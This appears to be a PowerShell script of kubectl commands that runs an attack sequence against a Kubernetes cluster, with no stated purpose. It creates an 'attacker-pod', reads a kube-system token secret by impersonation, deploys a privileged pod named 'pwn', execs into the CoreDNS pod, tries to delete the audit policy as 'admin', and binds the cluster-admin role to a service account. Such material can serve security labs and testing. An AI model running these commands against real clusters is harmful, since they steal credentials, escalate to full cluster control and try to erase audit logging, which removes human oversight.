# Create namespace and set context
kubectl create ns secure-ops
kubectl config set-context --current --namespace=secure-ops

# Create service account
kubectl create sa monitoring

# Create attacker pod
kubectl run attacker-pod --image=alpine --command -- sleep 3600

# Check permissions
kubectl auth can-i get secrets --as=system:serviceaccount:secure-ops:monitoring

# Get secret from kube-system
$secretName = kubectl get secrets -n kube-system | Select-String "default-token" | Select-Object -First 1
if ($secretName) {
    $secretName = $secretName -split '\s+' | Select-Object -First 1
    kubectl get secret -n kube-system $secretName --as=system:serviceaccount:secure-ops:monitoring
}

# Create privileged pod YAML
$privilegedPodYaml = @"
apiVersion: v1
kind: Pod
metadata:
  name: privileged-pod
spec:
  containers:
  - name: pwn
    image: alpine
    command: ["sleep", "3600"]
    securityContext:
      privileged: true
  restartPolicy: Never
"@

$privilegedPodYaml | kubectl apply -f -

# Execute command in CoreDNS pod
$coreDnsPod = kubectl get pods -n kube-system | Select-String "coredns" | Select-Object -First 1
if ($coreDnsPod) {
    $coreDnsPodName = $coreDnsPod -split '\s+' | Select-Object -First 1
    kubectl exec -n kube-system $coreDnsPodName -- cat /etc/resolv.conf
}

# Attempt to delete audit policy (will likely fail without proper permissions)
kubectl delete -f /etc/kubernetes/audit-policy.yaml --as=admin

# Create RoleBinding
$roleBindingYaml = @"
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: escalate-binding
subjects:
- kind: ServiceAccount
  name: monitoring
  namespace: secure-ops
roleRef:
  kind: ClusterRole
  name: cluster-admin
  apiGroup: rbac.authorization.k8s.io
"@

$roleBindingYaml | kubectl apply -f -